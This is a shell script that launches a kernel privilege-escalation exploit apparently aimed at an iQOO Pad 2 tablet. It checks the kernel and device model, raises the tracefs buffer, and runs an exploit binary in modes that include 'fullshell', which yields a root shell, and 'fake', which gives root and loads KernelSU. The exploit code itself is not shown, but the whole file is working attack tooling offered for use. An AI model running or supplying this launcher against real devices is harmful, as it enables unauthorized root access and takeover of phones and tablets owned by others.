#!/system/bin/sh
# Device side of the iQOO Pad 2 exploit.  Run it from an adb shell or
# from Termux with rish:  sh /data/local/tmp/on_device.sh [fullshell|fake]

MODE="${1:-fullshell}"
D=/data/local/tmp
BIN="$D/timer_ipa2453"

echo "[*] kernel: $(uname -r)"
echo "[*] model : $(getprop ro.product.model)"
[ -x "$BIN" ] || { echo "[x] missing $BIN"; exit 1; }

for TR in /sys/kernel/tracing /sys/kernel/debug/tracing; do
  [ -d "$TR" ] || continue
  echo 16384 > "$TR/buffer_size_kb" 2>/dev/null && echo "[*] tracefs ring raised ($TR)"
  break
done

case "$MODE" in
  btf)
    echo "[*] reading the kernel layout from BTF"
    cd "$D" || exit 1
    ./timer_ipa2453 btf
    ;;
  preflight)
    echo "[*] running preflight (read only, no exploit code)"
    cd "$D" || exit 1
    ./timer_ipa2453 preflight 2>&1 | tee /data/local/tmp/preflight.log
    echo "[*] log: /data/local/tmp/preflight.log"
    ;;
  fullshell)
    echo "[*] running fullshell (root shell + proof)"
    cd "$D" || exit 1
    exec ./timer_ipa2453 fullshell < probe.sh
    ;;
  fake)
    echo "[*] running fake (root + KernelSU late-load)"
    cd "$D" || exit 1
    exec ./timer_ipa2453 fake
    ;;
  *)
    echo "usage: $0 [btf|preflight|fullshell|fake]"; exit 1
    ;;
esac
